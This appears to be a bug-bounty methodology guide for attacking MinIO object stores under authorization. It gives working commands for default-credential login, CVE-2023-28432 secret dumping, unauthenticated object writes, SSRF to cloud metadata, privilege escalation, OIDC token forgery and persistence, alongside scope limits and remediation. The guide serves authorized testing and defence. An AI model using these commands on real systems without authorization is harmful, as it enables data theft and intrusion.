---
technology: "MinIO"
kind: bug-bounty-methodology
audience: ai-agent
family: databases
version: "1.1"
source: "corpus-mined (2 writeups — pass 1 wave 4, 2026-11-12) + upstream-verified (GHSA-6xvq-wj2x-3h3q CVE-2023-28432, GHSA-m4qq-5f7c-693q CVE-2021-21287, MinIO root-credential docs); enrichment 2026-12-02 added current-year advisories (GHSA-jjjj-jwhf-8rgr CVE-2025-62506, GHSA-cwq8-g58r-32hg CVE-2024-55949, GHSA-9c4q-hq6p-c237 CVE-2026-40344, CVE-2026-41145, GHSA-5cx5-wh4m-82fh CVE-2026-33322) and the minio/minio repository-archival status"
provenance: "corpus-grounded: 3 contributing writeups (internal coverage ledger, gate documented in header); upstream CVEs verified against primary sources during enrichment; basis of this page summarized from the unit ledger; 2026-12-02 enrichment verified current-year MinIO advisories and the Apr-2026 community-repo archival against GitHub/GHSA/NVD primary sources"
last-refresh: "2026-12-02"
---

# MinIO bug-bounty methodology

Companion overview: [[minio]].

**Audience / rules of engagement.** Bug-bounty hunters and red teamers under written authorization. MinIO is an object store, so almost every finding here touches real stored data: keep reads to the minimum a proof needs, never exfiltrate bucket contents wholesale, and treat the write/escalation primitives (Phase 4b, Phase 6) as explicitly state-changing — gate them on authorization and demonstrate with a single benign marker, not with real objects. Every technique below is single-request and low-volume unless a decision point says otherwise.

Observed anchors: metrics → version → CVE-2023-28432 env dump → `mc` bucket looting; and app config leaking the access pair → AWS CLI against a custom-port endpoint → SSH keys in a bucket. Both observed chains are credential-events; the CVEs below are the credential *sources*.

> **Project status is now itself a finding.** The community `minio/minio` repository was **archived (read-only) on 2026-04-25** and marked "no longer maintained"; the last tagged community release is `RELEASE.2025-10-15T17-29-55Z` and upstream no longer publishes pre-compiled community binaries (source-only, AGPLv3, "no obligation to support"). Consequences you exploit and report: (1) the fixes for the 2026 advisories below (`CVE-2026-40344`, `CVE-2026-41145`, `CVE-2026-33322`) ship **only in the commercial AIStor line** — a community deployment *cannot* patch them through any tagged community release and is therefore permanently exposed; (2) a deployment self-built from `@latest` after October 2025 still carries none of those fixes. Fingerprinting the edition and the release date (Phase 0) is now load-bearing for severity, because "upgrade to the fixed release" is not an available remediation on the community edition — the honest recommendation is migration or network isolation. *(GitHub archive banner + README verified 2026-12-02.)*

## Where the money is (triage priority)

Work these in order of expected payout against the release you fingerprint in Phase 0. The first two are the overwhelming majority of real MinIO compromises; the rest matter on the specific version/config you confirm.

| Priority | Class | MinIO shape | Gate / precondition | Typical severity |
|---|---|---|---|---|
| 1 | Unauth env/root-cred dump | `POST /minio/bootstrap/v1/verify` returns all `MINIO_*` env incl. root password | **Distributed** deploy, build in the 28432 window | Critical |
| 2 | Default or leaked root creds | `minioadmin:minioadmin`, or an access pair in app config/env | Root bypasses all IAM — whole store | Critical |
| 3 | OIDC JWT alg confusion → consoleAdmin | Forge an ID token signed with the OIDC client secret (CVE-2026-33322) | OIDC configured; client secret known/leaked | Critical |
| 4 | Privilege escalation from a restricted key | Session-policy bypass via self-created svcacct (CVE-2025-62506); IAM import (CVE-2024-55949) | Any restricted service/STS key | High |
| 5 | Unauthenticated object write | Unsigned-trailer / Snowball auto-extract signature bypass (CVE-2026-40344 / -41145) | Build before AIStor 2026-04-11; **integrity** | High |
| 6 | Anonymous / public bucket read | Per-bucket policy grants `*`; unsigned `GetObject`/`ListBucket` | No creds needed | Medium–High |
| 7 | Console Browser-API SSRF | URL-fetching features reach IMDS/internal (CVE-2021-21287) | Old build + a console account | Medium |
| 8 | Overbroad / per-key scope abuse | A scoped key reads more than intended; stale svcacct/STS | Any valid key | Low–Medium |

Phases 0–2 build the credential map; Phases 3–6 are where the payouts are; Phase 7 is the report.

## Phase 0 — Recon and version-gating

**Goal:** confirm the port is a MinIO S3/admin surface, and extract the release string — it gates 28432, 33322, 40344/41145, and (because the project is archived) whether any patch even exists.

```
9000/tcp  open  http  Golang net/http (Server: MinIO)
9001/tcp  open  http  (console, newer releases)
54321/tcp open  http  Server: MinIO        ← custom ports are common; trust the header
nmap -sV -p 9000,9001 --script http-server-header 198.51.100.x
```

Any HTTP port that answers `HEAD /` with `Server: MinIO` or S3-style XML errors (`Content-Type: application/xml`, `X-Amz-Request-Id`) is the S3 API regardless of port. Grab the release string early — it gates every version-dependent CVE:

```bash
curl -s http://198.51.100.x:9000/ | head -c 300          # XML AccessDenied (API alive)
curl -s http://198.51.100.x:9000/minio/health/live        # 200 = server up, no auth needed
curl -s http://198.51.100.x:9000/minio/prometheus/metrics | grep -i version   # if metrics public
```

Expected shapes to confirm the fingerprint and record as your baseline:

```
# unauth root GET — the XML error is the "this is S3/MinIO" tell
<?xml version="1.0" encoding="UTF-8"?>
<Error><Code>AccessDenied</Code><Message>Access Denied.</Message>
<Resource>/</Resource><RequestId>...</RequestId><HostId>...</HostId></Error>

# health probe
200   (empty body)  — server is live, no auth

# metrics (only if MINIO_PROMETHEUS_AUTH_TYPE=public), version label present
minio_software_version_info{...,version="2023-03-13T19:46:17Z"} 1
```

Where the version hides when `/metrics` is auth-gated: the console login page HTML/JS references a build hash; `mc admin info` (once you have any key) prints it exactly; the `X-Amz-*` error envelope and `Server` header confirm the product even without a version. If you have the version, decide immediately:

- **Distributed vs single-node?** Only distributed (cluster) deployments expose `/minio/bootstrap/v1/verify` (Phase 4). A single `Server: MinIO` on one host does not settle this — probe the endpoint directly (it is the cheapest test in the whole method).
- **Release in a CVE window?** Compare the version string against the table in "Verified CVE quick table." A build before `RELEASE.2026-04-11T03-20-12Z` is a candidate for the unauth-write class; before `RELEASE.2026-03-17T21-25-16Z` with OIDC is a 33322 candidate; before `RELEASE.2023-03-20T20-16-18Z` is a 28432 candidate.
- **Community or AIStor?** If the build is at or before `RELEASE.2025-10-15T17-29-55Z` it is the frozen community line — *no patch path exists* for the 2026 CVEs (see the status box). A build dated 2026+ is AIStor and may be patched; confirm against the fixed-release dates.

**Evidence to capture:** the `Server` header, the XML error body verbatim, the health 200, and the exact version string with how you obtained it. These are your diff baseline and your severity justification.

## Phase 1 — Default and guessed credentials

**Precondition:** API confirmed alive (Phase 0). **Goal:** the cheapest total-compromise path — the documented default pair.

```bash
mc alias set tgt http://198.51.100.x:9000 minioadmin minioadmin
mc ls tgt                                                    # buckets = root works
```

Expected decision outputs:

```
# success — you are root, go to Phase 3
[2026-01-02 10:00:00 UTC]     0B backups/
[2026-01-02 10:00:00 UTC]     0B uploads/

# failure — creds wrong or changed
mc: <ERROR> Unable to list buckets. Access Denied.
```

Console login with the same pair at `http://198.51.100.x:9000` (or :9001). The default applies whenever the root env vars are unset — upstream's own docs state that if `MINIO_ROOT_USER` is unset the server defaults to `minioadmin` (and likewise the password). **Decision:** any bucket listing → Phase 3. `AccessDenied` → try harvested keys (Phase 2), then CVE-2023-28432 (Phase 4), then anonymous bucket access (Phase 5), then the escalation/write CVEs if the version fits.

**Scope discipline:** try the *one* documented default and any pair the program hands you. Do **not** run a credential-stuffing wordlist against the login — that is a flood, it is noisy, and it is almost never where MinIO falls. MinIO falls to the default pair or to a leaked pair, not to online brute force.

**Evidence:** the exact `mc ls` output (success) or the `AccessDenied` (failure), plus a note that the pair tried was the documented default.

## Phase 2 — Credential harvesting (app-side)

**Goal:** the most common *real* path — the access pair leaks from the application that consumes MinIO. Once you have file read, an admin panel, or repo access, grep for:

- `MINIO_ROOT_USER` / `MINIO_ROOT_PASSWORD` (env blocks, docker-compose, k8s secrets/manifests)
- S3 settings pages in CMS/admin UIs (one observed chain: the platform's storage settings showed access key + secret in cleartext)
- `~/.aws/credentials`, `~/.mc/config.json` (mc aliases store plaintext pairs), application `.env` (`S3_ACCESS_KEY=`, `S3_SECRET_KEY=`, `AWS_*`)
- presigned URLs in logs/HTML/JS — the `X-Amz-Credential=` query param embeds the access key ID, and a leaked unexpired presigned URL is itself a scoped read/write grant

Then drive the S3 API with either client:

```bash
aws configure --profile tgt          # paste harvested access key / secret
aws --profile tgt --endpoint-url=http://198.51.100.x:9000 s3 ls
aws --profile tgt --endpoint-url=http://198.51.100.x:9000 s3 ls s3://internal
aws --profile tgt --endpoint-url=http://198.51.100.x:9000 s3 cp s3://internal/.ssh/id_ed25519 ./
```

The deployment-config shape that produces this, as a pair:

```yaml
# VULNERABLE — root defaults to minioadmin:minioadmin (env unset), console public
services:
  minio:
    image: minio/minio
    command: server /data --console-address ":9001"
    ports: ["9000:9000", "9001:9001"]
    # no MINIO_ROOT_USER / MINIO_ROOT_PASSWORD  ->  minioadmin:minioadmin

# SECURE — unique root creds from a secret store, browser off if unused, bound privately
    environment:
      MINIO_ROOT_USER_FILE: /run/secrets/minio_root_user
      MINIO_ROOT_PASSWORD_FILE: /run/secrets/minio_root_pass
      MINIO_BROWSER: "off"          # S3 API still up; console surface removed
```

**Scope discipline:** harvest from sources you are authorized to read; a single `GetObject` of one named secret (the `id_ed25519` above) proves the chain — do not recursively pull the bucket. **Evidence:** where the key was found (settings page screenshot / file path, redacted), and one authenticated `aws s3 ls` showing the key is live.

## Phase 3 — Bucket enumeration and looting (with any valid key)

**Precondition:** a working access pair (Phase 1 or 2). **Goal:** map the store and prove impact with minimal data touched.

```bash
mc alias set tgt http://198.51.100.x:9000 <ACCESS> <SECRET>
mc ls tgt                 # all buckets
mc ls tgt/<bucket> --recursive
mc stat tgt/<bucket>/home_backup.tar.gz     # prove existence/size WITHOUT downloading
mc cp tgt/<bucket>/home_backup.tar.gz .      # download only when a proof needs the bytes
```

High-yield object classes seen in practice: `home_backup.tar.gz` and `.ssh/` keys (home-dir backups), config dumps, DB exports, presigned URL secrets. Check `mc admin` surfaces too — a root key allows `mc admin info` (topology, versions, users) and user/policy administration.

Decide what the key *is*: run `mc admin info tgt`. If it returns server topology and user lists, the key is root or has admin actions — go to Phase 6 (escalation/persistence). If `mc admin info` is denied but `mc ls` works, it is a scoped S3 key — enumerate what it can reach and test whether its scope is broader than intended (Phase 6 escalation CVEs may still apply from a restricted key).

**Scope discipline:** `mc stat` / `mc ls` prove existence and size with zero object bytes transferred — prefer them for the inventory. Download a single representative object only when the report needs the content to establish severity (a DB dump's schema header, a private key's type). Never mirror a bucket; never touch production write paths here.

**Evidence:** `mc ls` bucket inventory, `mc stat` on the crown-jewel object (name + size + last-modified), and at most one small redacted sample proving the content class.

## Phase 4 — CVE-2023-28432: unauthenticated environment dump (verified upstream)

GHSA-6xvq-wj2x-3h3q / CVE-2023-28432 — in **cluster deployments** (distributed MinIO), `POST /minio/bootstrap/v1/verify` returns the server system config including every `MINIO_*` env var — `MINIO_ROOT_USER`, `MINIO_ROOT_PASSWORD`, KMS keys — with no authentication (the advisory's `VerifyHandler` in `cmd/bootstrap-peer-server.go` builds the map from every `MINIO_`-prefixed variable minus a short skip list and JSON-encodes it). Affected from `RELEASE.2021-08-31T05-46-54Z` onward until fixed in `RELEASE.2023-03-20T20-16-18Z` (reporter RicterZ; an observed build `2023-03-13T19:46-17Z` falls inside the window):

```bash
curl -s -XPOST http://198.51.100.x:9000/minio/bootstrap/v1/verify | jq
#  "MinioEnv": { "MINIO_ROOT_USER": "...", "MINIO_ROOT_PASSWORD": "...", ... }
```

Expected outputs and the decision they drive:

```
# VULNERABLE — env dumped (single-node builds may still answer if clustered-capable)
{ "MinioEnv": { "MINIO_ROOT_USER": "admin", "MINIO_ROOT_PASSWORD": "S3cr3t...", ... } }
#   -> take the pair to Phase 3

# PATCHED or non-distributed — endpoint rejects or 404s
403 / {"Code":"...","Message":"..."}   or   404
```

Take the pair to Phase 3. Finding the endpoint usually requires the internal cluster hostname/path first — mine metrics pages and app JS for `<host>/minio/v2/metrics/cluster` URLs (one observed disclosure chain was exactly that). The companion `CVE-2023-28434` (same disclosure, adds that a leaked service-account token can be replayed to the peer API) is worth a one-line check if 28432 lands but the env is sanitized.

**Scope discipline / evidence:** this is a single unauthenticated POST — safe to run once. Capture the request line and the `MinioEnv` keys present (redact the secret value in the report; proving the *key names* are returned is the finding, you do not need to publish the password). State that the credentials were rotated/flagged, not used beyond confirming Phase 3 access.

### Phase 4b — Unauthenticated object write (CVE-2026-40344 / CVE-2026-41145) — STATE-CHANGING, gated

Two 2026 advisories make MinIO **write** objects without a valid request signature. CVE-2026-40344 (GHSA-9c4q-hq6p-c237, CWE-287, aggregated CVSS ~8.8) is a missing signature verification in the Snowball auto-extract path (`PutObjectExtractHandler`); CVE-2026-41145 is the sibling via a query-string credential signature bypass in **unsigned-trailer** uploads (`STREAMING-UNSIGNED-PAYLOAD-TRAILER`). Both let a caller write arbitrary objects without presenting a valid secret-key signature. Affected roughly `RELEASE.2023-05-18T00-05-36Z` → `< RELEASE.2026-04-11T03-20-12Z` — **and because that fixed release is AIStor-only, every community build is permanently affected** (status box). The signed `STREAMING-AWS4-HMAC-SHA256-PAYLOAD-TRAILER` variant is the safe path the fix enforces.

This is an **integrity primitive** (write/overwrite), not a read. Do not demonstrate it against live data. Under explicit authorization only, prove it with a single zero-byte marker in a throwaway or clearly-test bucket you are allowed to touch:

```bash
# AUTHORIZED, state-changing: write ONE benign marker, never overwrite real objects.
# Snowball/extract shape (40344): a tar PUT with the auto-extract header, unsigned trailer path.
curl -s -X PUT "http://198.51.100.x:9000/<test-bucket>/poc-$(date +%s).txt" \
  -H 'X-Amz-Meta-Snowball-Auto-Extract: false' \
  -H 'X-Amz-Content-Sha256: STREAMING-UNSIGNED-PAYLOAD-TRAILER' \
  --data-binary 'authorized-write-poc' -i
# VULNERABLE: 200 and the object is readable back; PATCHED: 403 SignatureDoesNotMatch
```

The exact wire form varies by variant and version — treat the advisory (GHSA-9c4q-hq6p-c237 and the CVE-2026-41145 record) as the source of truth for the precise header/trailer framing, confirm with a single probe, and stop at one marker object. **Evidence:** the request, the `200`, and a follow-up `GET`/`mc stat` showing the marker exists — then delete it and note the cleanup. Report as an integrity/availability issue: an attacker who can write unauthenticated can plant, poison, or ransom objects.

## Phase 5 — Anonymous bucket access and SSRF

- **Public buckets**: with no credentials at all, test per-bucket anonymous ops — S3 ListObjects/GetObject succeed where the bucket policy grants `*`. `curl http://198.51.100.x:9000/<bucket>/` and awscli with `--no-sign-request` against guessed names (backups, uploads, internal, data). With a key, read the policy directly: `mc anonymous get tgt/<bucket>` (older `mc policy get`).

```bash
# unauth list/read if the bucket policy allows anonymous
curl -s http://198.51.100.x:9000/backups/ | head         # XML ListBucketResult if public
aws --no-sign-request --endpoint-url=http://198.51.100.x:9000 s3 ls s3://backups
```

The policy shape, as a pair:

```json
// VULNERABLE — anonymous read of the whole bucket (Principal "*", no condition)
{ "Version": "2012-10-17", "Statement": [{
    "Effect": "Allow", "Principal": {"AWS": ["*"]},
    "Action": ["s3:GetObject", "s3:ListBucket"],
    "Resource": ["arn:aws:s3:::backups", "arn:aws:s3:::backups/*"] }] }

// SECURE — no anonymous statement; access only via authenticated IAM principals,
// or short-lived presigned URLs minted server-side (never a standing public grant)
```

Distinguish *intended* public buckets (a CDN/assets bucket) from accidental ones (a `backups`/`db-dumps` bucket with `*`) — only the latter is a finding. **Scope discipline:** confirm anonymous read with one `ListBucket` + one `GetObject` of a non-sensitive object; do not enumerate a wordlist of bucket names at volume.

- **CVE-2021-21287 console SSRF** (GHSA-m4qq-5f7c-693q, Moderate, affected `RELEASE.2019-12-17T23-16-33Z`+, fixed `RELEASE.2021-01-30T00-20-58Z`): the Browser API's URL-fetching logic let a console-authenticated user point the server at arbitrary URLs — cloud metadata (`http://169.254.169.254/...`), internal HTTP services. Workaround `MINIO_BROWSER=off`. With any console account on an old build, use it for internal recon and credential theft where IMDS lives. **Evidence:** the single request whose response body or timing proves the server fetched your canary/internal target; do not scan the internal network.

## Phase 6 — Privilege escalation, OIDC forgery, and post-exploitation

### 6.1 Escalation from a restricted key (current-year)

Two verified advisories turn a *scoped* key into more than it should be — relevant exactly when Phase 3 says your key is not root:

- **CVE-2025-62506** (GHSA-jjjj-jwhf-8rgr, CVSS 8.1, CWE-863) — **session-policy bypass in service accounts / STS.** A restricted service or STS account can escape its inline session policy by creating a *new* service account for the same parent user without specifying a policy; the new key inherits the parent's full privileges. Root cause: the authorization code checked only for an explicit *deny* (`DenyOnly`) instead of verifying the action was *allowed* (`cmd/iam.go`, `isAllowedBySessionPolicyForServiceAccount`). Affected all builds **before `RELEASE.2025-10-15T17-29-55Z`** — which is the *last* community release, so every community edition is affected with no patched community build.

```bash
# from a restricted service/STS key: create a svcacct for yourself with NO --policy
mc alias set low http://198.51.100.x:9000 RESTRICTED_AK RESTRICTED_SK
mc admin svcacct add low RESTRICTED_AK            # omit --policy
# pre-fix: the returned key carries the PARENT's full privileges, not the session policy's
mc alias set esc http://198.51.100.x:9000 <NEW_AK> <NEW_SK>
mc admin info esc                                 # admin surface now reachable = escalation proven
```

- **CVE-2024-55949** (GHSA-cwq8-g58r-32hg, privilege escalation in the **IAM import API**, aggregated CVSS ~9.3, fixed `RELEASE.2024-12-13T22-19-12Z`) — the IAM import endpoint lacked a permission check, letting a user import policy mappings that raise their own privileges. If you hold a key with any IAM-import reach on a pre-fix build, test whether you can import a mapping that grants yourself a stronger policy. One-line context only; it predates the current window but is still live on unpatched stores.

**Evidence:** the restricted key's original policy (`mc admin policy info` / the STS session policy), the escalation command, and one admin action that the original key could not perform.

### 6.2 OIDC JWT algorithm confusion (CVE-2026-33322)

GHSA-5cx5-wh4m-82fh, CVSS 9.8, CWE-287. On OIDC-configured MinIO before `RELEASE.2026-03-17T21-25-16Z` (AIStor; affected from `RELEASE.2022-11-08T05-27-07Z`), an attacker who knows the OIDC **client secret** can exploit JWT algorithm confusion to forge identity tokens and obtain S3 credentials with *any* policy — including `consoleAdmin`. Precondition is the client secret (leaked config, a shared/guessable value, or a misconfigured public client). The exchange is the standard STS web-identity call:

```bash
# AssumeRoleWithWebIdentity with a forged/alg-confused ID token (client secret known)
curl -s "http://198.51.100.x:9000/?Action=AssumeRoleWithWebIdentity&Version=2011-06-15&WebIdentityToken=<forged-jwt>" | xmllint --format -
# returns AccessKeyId / SecretAccessKey / SessionToken with the mapped (admin) policy
```

Remediation is pinning a single accepted algorithm in the OIDC config; on the community edition there is no patched release, so the only fix is config hardening or migration. **Evidence:** the forged token's header/claims, the STS response granting credentials, and one action proving the mapped policy — without using the admin access beyond proof.

### 6.3 Persistence and follow-the-data (with root/admin)

- Root on MinIO = durable persistence: create service-account access keys or IAM users under an innocuous policy (`mc admin user add`, `mc admin svcacct add`) and note them for the report (and for cleanup).
- Bucket contents → follow the data: SSH keys for lateral movement, DB dumps for offline cracking, app secrets for the next box.
- `mc admin config get` (root) dumps server config — notification targets (webhooks with embedded URLs/tokens) and KMS settings included.

**Scope discipline:** any account/key you create for persistence is a state change — record it explicitly and remove it during cleanup. Do not leave test IAM users behind.

## Phase 7 — Reporting

Rank: unauth env/root-cred dump (28432) > default or leaked root creds (total store access) > OIDC alg-confusion to consoleAdmin (33322) > restricted-key escalation (62506 / 55949) > unauthenticated object write (40344 / 41145, integrity) > anonymous bucket read > console SSRF > per-key scope abuse. Lead each finding with impact, give a single-request PoC with expected-vs-actual, redact secret *values* (proving the key *names* or the `200` is the finding), and note cleanup of any account/object you created.

Recommend, in order of leverage: root creds always set and rotated; **plan migration off the archived community edition** (the honest fix for the 2026 CVEs, since no community patch exists) or isolate it to a trusted network segment; `MINIO_BROWSER=off` if the console is unused; OIDC pinned to one algorithm with the client secret rotated; metrics/console never public; IMDSv2 where the SSRF class matters.

## Noise and scope discipline (what NOT to do at volume)

- **No credential-stuffing floods** on the console login — try the documented default and program-issued pairs only (Phase 1).
- **No bucket-name brute force at scale** — a short guessed set (backups, uploads, internal, data) is recon; a wordlist sweep is noise and may trip rate limits/alerts.
- **No bucket mirroring / mass exfiltration** — `mc stat`/`mc ls` prove existence; one small redacted sample proves content class.
- **State-changing primitives are gated:** the unauth-write CVEs (4b), svcacct/user creation (6), and any IAM import (6.1) change server state — run them only under explicit authorization, with a single benign marker, and clean up.
- **Single-request CVE probes:** 28432, the write bypass, and the SSRF are each one request — never loop them.

## Verified CVE quick table

Weighted to current-year, live techniques. Verify the exact window against the linked advisory before relying on a version boundary; **"Fixed" for 2026 rows means an AIStor release the community edition never received** (see status box).

| CVE | Class | Precondition | Affected → Fixed | Source |
|---|---|---|---|---|
| CVE-2026-33322 | OIDC JWT algorithm confusion → consoleAdmin (9.8) | OIDC on; client secret known | `2022-11-08T05-27-07Z` → AIStor `2026-03-17T21-25-16Z` | GHSA-5cx5-wh4m-82fh |
| CVE-2026-40344 | Unauth object write — Snowball auto-extract signature bypass (~8.8) | write path reachable | `2023-05-18T00-05-36Z` → AIStor `2026-04-11T03-20-12Z` | GHSA-9c4q-hq6p-c237 |
| CVE-2026-41145 | Unauth object write — unsigned-trailer query-string signature bypass | write path reachable | → AIStor `2026-04-11T03-20-12Z` | CVE-2026-41145 record |
| CVE-2025-62506 | Session-policy bypass → parent privileges (8.1) | restricted service/STS key | all builds `< 2025-10-15T17-29-55Z` (last community) | GHSA-jjjj-jwhf-8rgr |
| CVE-2024-55949 | IAM import privilege escalation (~9.3) | key with IAM-import reach | `< RELEASE.2024-12-13T22-19-12Z` | GHSA-cwq8-g58r-32hg |
| CVE-2023-28432 | Unauth env/root-cred dump (Critical) | **distributed** deploy | `2021-08-31T05-46-54Z` → `2023-03-20T20-16-18Z` | GHSA-6xvq-wj2x-3h3q |
| CVE-2021-21287 | Console Browser-API SSRF (Moderate) | old build + console account | `2019-12-17T23-16-33Z`+ → `2021-01-30T00-20-58Z` | GHSA-m4qq-5f7c-693q |

## Coverage closeout — falsifiable claims

Frame coverage as claims you attacked and could not break; record method, payload, result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An unauthenticated request dumps the server environment | `POST /minio/bootstrap/v1/verify` 403/404s and no other unauth endpoint returns `MINIO_*` (Phase 4) |
| The default root pair works | `minioadmin:minioadmin` returns `AccessDenied` on `mc ls` and console (Phase 1) |
| A credential leaks from the consuming app/config/presigned URLs | no `MINIO_ROOT_*`/access pair found in reachable config, settings UI, or `.mc`/`.aws` files (Phase 2) |
| An unauthenticated caller can write an object | the unsigned-trailer / Snowball probe returns `403 SignatureDoesNotMatch` (Phase 4b) |
| A restricted key can escalate to its parent's privileges | self-created svcacct still carries the session policy; IAM import denied (Phase 6.1) |
| An OIDC token can be forged to admin | client secret is not obtainable, or the server pins one algorithm and rejects the confusion token (Phase 6.2) |
| A bucket is anonymously readable | every tested bucket returns `AccessDenied` to `--no-sign-request` and policies carry no `*` statement (Phase 5) |

The claim you can rarely close from outside: whether a *community* deployment can be patched at all — it cannot for the 2026 CVEs, so any such finding's residual risk is a migration/isolation requirement on the operator, not an available upgrade.

## Tool map (prose)

mc (the official MinIO client — `alias set`, `ls`, `stat`, `cp`, `anonymous`, and the `admin` subcommands `info`/`user`/`policy`/`svcacct`/`config`) as the primary driver; the AWS CLI (`aws s3*`/`aws s3api` with `--endpoint-url`, and `--no-sign-request` for anonymous checks) since MinIO is SigV4-compatible end to end; curl for unauth endpoints (bootstrap verify, health, metrics, XML errors, the write-bypass and SSRF probes) and for the STS `AssumeRoleWithWebIdentity` exchange; jq/xmllint for the env dump and STS XML; metasploit/nuclei templates for 28432 where an org prefers them. The tools vault holds per-tool reference notes.

## References

- GHSA-6xvq-wj2x-3h3q — MinIO information disclosure in cluster deployment (CVE-2023-28432) — https://github.com/minio/minio/security/advisories/GHSA-6xvq-wj2x-3h3q
- GHSA-m4qq-5f7c-693q — MinIO Browser API SSRF (CVE-2021-21287) — https://github.com/minio/minio/security/advisories/GHSA-m4qq-5f7c-693q
- GHSA-jjjj-jwhf-8rgr — MinIO privilege escalation via session policy bypass in service accounts and STS (CVE-2025-62506) — https://github.com/minio/minio/security/advisories/GHSA-jjjj-jwhf-8rgr
- GitLab advisory, CVE-2025-62506 — https://advisories.gitlab.com/golang/github.com/minio/minio/CVE-2025-62506/
- GHSA-cwq8-g58r-32hg — MinIO privilege escalation in IAM import API (CVE-2024-55949) — https://github.com/advisories/GHSA-cwq8-g58r-32hg
- GHSA-9c4q-hq6p-c237 / CVE-2026-40344 — MinIO unauthenticated object write (Snowball auto-extract signature bypass) — https://www.cve.org/CVERecord?id=CVE-2026-40344
- NVD, CVE-2026-40344 — https://nvd.nist.gov/vuln/detail/CVE-2026-40344
- CVE-2026-41145 — MinIO unauthenticated object write (unsigned-trailer signature bypass; sibling of 40344, same fixed release) — https://www.cve.org/CVERecord?id=CVE-2026-41145
- GHSA-5cx5-wh4m-82fh — MinIO JWT algorithm confusion in OIDC authentication (CVE-2026-33322) — https://github.com/advisories/GHSA-5cx5-wh4m-82fh
- NVD, CVE-2026-33322 — https://nvd.nist.gov/vuln/detail/CVE-2026-33322
- minio/minio repository (archived banner "archived by the owner on Apr 25, 2026", README "no longer maintained", source-only distribution) — https://github.com/minio/minio
- MinIO single-node docs: root credential defaults (`minioadmin` when `MINIO_ROOT_USER`/`_PASSWORD` unset) — https://min.io/docs/minio/linux/index.html
- Arch Linux security tracker, CVE-2021-21287 (SSRF, metadata reachability, `MINIO_BROWSER=off`) — https://security.archlinux.org/CVE-2021-21287
